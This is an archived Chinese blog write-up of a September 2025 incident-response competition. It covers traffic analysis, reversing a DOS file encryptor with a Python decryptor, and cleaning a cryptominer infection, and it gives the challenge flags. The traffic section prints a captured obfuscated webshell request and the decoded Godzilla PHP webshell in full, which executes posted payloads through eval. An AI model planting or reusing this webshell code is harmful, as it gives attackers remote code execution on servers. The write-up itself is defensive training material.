---
title: 2025年Solar应急响应公益月赛-9月
author: butt3rf1y
blog_name: (｡･ω･｡)Welcome~
blog_url: https://buutt3rf1y.github.io/
source_url: https://buutt3rf1y.github.io/2025/10/10/2025%E5%B9%B4Solar%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94%E5%85%AC%E7%9B%8A%E6%9C%88%E8%B5%9B-9%E6%9C%88
published_at: '2025-10-10'
archived_at: '2027-01-01'
category: 07-blueteam-defense
tags:
- 应急响应
summary: Wireshark查看流量包内容发现 1pass=eval%28base64_decode%28strrev%28urldecode%28%27K0QfK0QfgACIgoQD9BCIgACIgACIK0wOpkXZrRCLhRXYkRCKlR2bj5WZ90VZtFmTkF2bslXYwRyWO9USTNVRT9FJ...
license: 版权归原作者所有
content_hash: sha256:976c4b025ba417a6c73e6100fffe533068d42720c058569207553ed1d0fe74ce
---

> **原文标题**：2025年Solar应急响应公益月赛-9月
> **作者 / 博客**：butt3rf1y（[(｡･ω･｡)Welcome~](https://buutt3rf1y.github.io/)）
> **原文链接**：<https://buutt3rf1y.github.io/2025/10/10/2025%E5%B9%B4Solar%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94%E5%85%AC%E7%9B%8A%E6%9C%88%E8%B5%9B-9%E6%9C%88>
> **发布日期**：2025-10-10 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Wireshark

查看流量包内容发现

```php
pass=eval%28base64_decode%28strrev%28urldecode%28%27K0QfK0QfgACIgoQD9BCIgACIgACIK0wOpkXZrRCLhRXYkRCKlR2bj5WZ90VZtFmTkF2bslXYwRyWO9USTNVRT9FJgACIgACIgACIgACIK0wepU2csFmZ90TIpIybm5WSzNWazFmQ0V2ZiwSY0FGZkgycvBnc0NHKgYWagACIgACIgAiCNsXZzxWZ9BCIgAiCNsTK2EDLpkXZrRiLzNXYwRCK1QWboIHdzJWdzByboNWZgACIgACIgAiCNsTKpkXZrRCLpEGdhRGJo4WdyBEKlR2bj5WZoUGZvNmbl9FN2U2chJGIvh2YlBCIgACIgACIK0wOpYTMsADLpkXZrRiLzNXYwRCK1QWboIHdzJWdzByboNWZgACIgACIgAiCNsTKkF2bslXYwRCKsFmdllQCK0QfgACIgACIgAiCNsTK5V2akwCZh9Gb5FGckgSZk92YuVWPkF2bslXYwRCIgACIgACIgACIgAiCNsXKlNHbhZWP90TKi8mZul0cjl2chJEdldmIsQWYvxWehBHJoM3bwJHdzhCImlGIgACIgACIgoQD7kSeltGJs0VZtFmTkF2bslXYwRyWO9USTNVRT9FJoUGZvNmbl1DZh9Gb5FGckACIgACIgACIK0wepkSXl1WYORWYvxWehBHJb50TJN1UFN1XkgCdlN3cphCImlGIgACIK0wOpkXZrRCLp01czFGcksFVT9EUfRCKlR2bjVGZfRjNlNXYihSZk92YuVWPhRXYkRCIgACIK0wepkSXzNXYwRyWUN1TQ9FJoQXZzNXaoAiZppQD7ciMhZ2MxImM2MzY0QjZmVGMn0TeltGJK0wOnQWYvxWehB3J9UWbh5EZh9Gb5FGckoQD7cyYkV2M4N3dyoXYxFzJ9M3chBHJK0QfK0wOERCIuJXd0VmcgACIgoQD9BCIgAiCNszYk4VXpRyWERCI9ASXpRyWERCIgACIgACIgoQD70VNxYSMrkGJbtEJg0DIjRCIgACIgACIgoQD7BSKrsSaksTKERCKuVGbyR3c8kGJ7ATPpRCKy9mZgACIgoQD7lySkwCRkgSZk92YuVGIu9Wa0Nmb1ZmCNsTKwgyZulGdy9GclJ3Xy9mcyVGQK0wOpADK0lWbpx2Xl1Wa09FdlNHQK0wOpgCdyFGdz9lbvl2czV2cApQD%27%29%29%29%29%3B&1qaz2wsx3edc=eu1uNDRjMzYyYjz%2Bu2uwAH1mNsWC9MvudxUD4GxD2vZHYhmcslPc4AT6kvwn72TiprEftRcyZvWaASZ2twUSoSXCZHZrgXp1OrZJTzbT5eJdLiAUCd1%2BqUmpgl2Orlfucw%2BsWVNIRc8GzsXv8ODt4jV5jXn%2FLQCpCbmD2OihJd4HtL0BEOlzQGrMYUiFNRFgou2Zmus5JThj7ts0VATS5%2FBmZjQ%3D
```

解密 webshell 内容

```python
import urllib.parse
import base64

data = "K0QfK0QfgACIgoQD9BCIgACIgACIK0wOpkXZrRCLhRXYkRCKlR2bj5WZ90VZtFmTkF2bslXYwRyWO9USTNVRT9FJgACIgACIgACIgACIK0wepU2csFmZ90TIpIybm5WSzNWazFmQ0V2ZiwSY0FGZkgycvBnc0NHKgYWagACIgACIgAiCNsXZzxWZ9BCIgAiCNsTK2EDLpkXZrRiLzNXYwRCK1QWboIHdzJWdzByboNWZgACIgACIgAiCNsTKpkXZrRCLpEGdhRGJo4WdyBEKlR2bj5WZoUGZvNmbl9FN2U2chJGIvh2YlBCIgACIgACIK0wOpYTMsADLpkXZrRiLzNXYwRCK1QWboIHdzJWdzByboNWZgACIgACIgAiCNsTKkF2bslXYwRCKsFmdllQCK0QfgACIgACIgAiCNsTK5V2akwCZh9Gb5FGckgSZk92YuVWPkF2bslXYwRCIgACIgACIgACIgAiCNsXKlNHbhZWP90TKi8mZul0cjl2chJEdldmIsQWYvxWehBHJoM3bwJHdzhCImlGIgACIgACIgoQD7kSeltGJs0VZtFmTkF2bslXYwRyWO9USTNVRT9FJoUGZvNmbl1DZh9Gb5FGckACIgACIgACIK0wepkSXl1WYORWYvxWehBHJb50TJN1UFN1XkgCdlN3cphCImlGIgACIK0wOpkXZrRCLp01czFGcksFVT9EUfRCKlR2bjVGZfRjNlNXYihSZk92YuVWPhRXYkRCIgACIK0wepkSXzNXYwRyWUN1TQ9FJoQXZzNXaoAiZppQD7ciMhZ2MxImM2MzY0QjZmVGMn0TeltGJK0wOnQWYvxWehB3J9UWbh5EZh9Gb5FGckoQD7cyYkV2M4N3dyoXYxFzJ9M3chBHJK0QfK0wOERCIuJXd0VmcgACIgoQD9BCIgAiCNszYk4VXpRyWERCI9ASXpRyWERCIgACIgACIgoQD70VNxYSMrkGJbtEJg0DIjRCIgACIgACIgoQD7BSKrsSaksTKERCKuVGbyR3c8kGJ7ATPpRCKy9mZgACIgoQD7lySkwCRkgSZk92YuVGIu9Wa0Nmb1ZmCNsTKwgyZulGdy9GclJ3Xy9mcyVGQK0wOpADK0lWbpx2Xl1Wa09FdlNHQK0wOpgCdyFGdz9lbvl2czV2cApQD"
decoded = base64.b64decode(data[::-1])
print(decoded.decode('utf-8', errors='ignore'))
```

拿到的是哥斯拉流量

```php
@session_start();
@set_time_limit(0);
@error_reporting(0);
function encode($D,$K){
    for($i=0;$i<strlen($D);$i++) {
        $c = $K[$i+1&15];
        $D[$i] = $D[$i]^$c;
    }
    return $D;
}
$pass='1qaz2wsx3edc';
$payloadName='payload';
$key='0eff44c362b13fa2';
if (isset($_POST[$pass])){
    $data=encode(base64_decode($_POST[$pass]),$key);
    if (isset($_SESSION[$payloadName])){
        $payload=encode($_SESSION[$payloadName],$key);
        if (strpos($payload,"getBasicsInfo")===false){
            $payload=encode($payload,$key);
        }
                eval($payload);
        echo substr(md5($pass.$key),0,16);
        echo base64_encode(encode(@run($data),$key));
        echo substr(md5($pass.$key),16);
    }else{
        if (strpos($data,"getBasicsInfo")!==false){
            $_SESSION[$payloadName]=encode($data,$key);
        }
    }
}
```

Cyber 解密

![](https://img.dkdun.cn/v1/2025/12/38ea55dbce7a8e4f.png)

将密文提取出来 base64 解密

```apache
flag{ccebdb78-4b5c-4252-b20a-0039913c5c94}
```

# 逆向

ida 看汇编流程

```gcode
文件头写 "ZX_LOCK" 和一个字节（取决于 word_1023E & 1）
获取系统时钟 (int 1Ah)，得到一个 seed (di)
从 FLAG.TXT 读到 unk_1012A，对每两个字节执行一系列加密变换
把 seed (word_1022A) 和加密后的数据写入 FLAG.ENC
```

gpt 秒了

```python
def decrypt(data: bytes, seed: int) -> bytes:

    result = bytearray()
    di = seed
    for i in range(0, len(data), 2):
        ax = int.from_bytes(data[i:i+2], "little")
        di = (di + 0xFADE) & 0xFFFF
        cx = ax & di
        cx = (~cx) & 0xFFFF
        dx = ax & cx
        dx = (~dx) & 0xFFFF
        tmp_ax = dx
        dx = di & cx
        dx = (~dx) & 0xFFFF
        tmp_ax = tmp_ax & dx
        tmp_ax = (~tmp_ax) & 0xFFFF
        result.extend(tmp_ax.to_bytes(2, "little"))
    return bytes(result)

def parse_flag_enc(filename="FLAG.ENC"):
    with open(filename, "rb") as f:
        content = f.read()

    assert content.startswith(b"ZX_LOCK")
    mode = content[7]
    seed = int.from_bytes(content[8:10], "little")
    enc_data = content[10:]

    dec = decrypt(enc_data, seed)

    if mode == 1 and dec[-1] == 0:
        dec = dec[:-1]

    return dec.decode(errors="ignore")

if __name__ == "__main__":
    flag = parse_flag_enc("FLAG.ENC")
    print("Decrypted FLAG:", flag)
```

flag

```1c
flag{D0s_L0ck3r_WitH_n4Nd_ExpRs!|solarsec_202509}
```

# 特洛伊挖矿木马事件排查

## 任务一

```dust
任务名称：提交挖矿文件的绝对路径
任务分数：100.00
任务类型：静态Flag
提交挖矿文件的绝对路径，最终以flag{/xxx/xxx}格式提交
```

查找 CPU 占用率顺序

```bash
ps aux --sort=-%cpu | head -20
```

![](https://img.dkdun.cn/v1/2025/12/c9a46f60adaf983a.png)

```dust
flag{/tmp/kworkerds}
```

## 任务二

```armasm
任务名称：提交挖矿文件的外联IP与端口
任务分数：100.00
任务类型：静态Flag
提交挖矿文件的外联的IP与端口，最终以flag{ip:port}格式提交
```

根据 PID 查找外联

![](https://img.dkdun.cn/v1/2025/12/c99181bfdf854fcd.png)

```apache
flag{104.21.6.99:10235}
```

## 任务三

```awk
任务名称：守护进程脚本的绝对路径
任务分数：100.00
任务类型：静态Flag
停止挖矿进程并尝试删除挖矿程序，根据异常判断，提交守护进程脚本的绝对路径，最终以flag{/xxx/xxx/xxx/xxx}提交
```

查看 /etc/cron.d 目录下文件

![](./images/01.webp)

```dust
flag{/usr/bin/.0guardian}
```

## 任务四

```awk
任务名称：异常处理
任务分数：100.00
任务类型：静态Flag
根据出现的异常及守护进程脚本，继续排查，以人为本，使用环境内浏览器访问：http://chat.internal-dev.net:8081 获取可疑网址，最终以flag{http://www.example.com}格式提交
```

![](https://img.dkdun.cn/v1/2025/12/8c5850344710c382.png)

```roboconf
flag{http://www.superlog-pro.com}
```

## 任务五

```awk
任务名称：分析病毒文件
任务分数：100.00
任务类型：静态Flag
分析病毒文件，提交其感染的所有程序，最终以flag{md5(/usr/bin/whoai,/usr/bin/ls,/usr/bin/top)}进行提交，顺序需以病毒文件中为准
```

根据网站，在浏览器找到下载的程序

![](./images/02.webp)

查找程序中的字符串

```bash
strings setup
```

拿到如下信息

```bash
/bin/ls,/bin/ps,/bin/cat,/bin/rm,/bin/ss,/usr/bin/stat,/usr/bin/top,/usr/bin/wget,/usr/bin/curl,/usr/bin/vi,/usr/bin/sudo
```

![](https://img.dkdun.cn/v1/2025/12/dfdc24a567a7b984.png)

```dust
flag{dac48e98a53b81b0218e2156e364f7ba}
```

## 任务六

```groovy
任务名称：修复系统并恢复文件完整性
任务分数：100.00
任务类型：静态Flag
修复系统并恢复文件完整性：已知所有程序被感染，当前系统属于断网状态，所以作者贴心的在/deb_final目录下存放了对应程序的deb包，请尝试恢复所有程序，恢复完毕后在/var/flag/1文件获取flag
```

覆盖安装

```bash
dpkg -i --force-confnew /deb_final/*.deb || true
```

![](https://img.dkdun.cn/v1/2025/12/d30860b70736d7db.png)

```llvm
flag{e510c5fca680b1b4bd5c9d8d6b3f4bdc}
```

## 任务七

```sqf
任务名称：最终清理
任务分数：100.00
任务类型：静态Flag
最终清理：删除挖矿程序、删除计划任务及守护进程及清除相关进程，等待片刻在/var/flag/2获取flag
```

修复文件之后，删除守护文件

![](https://img.dkdun.cn/v1/2025/12/36bbbd449ecc0bd8.png)

```llvm
flag{081ce3688c6cd6e2946125081381087c}
```
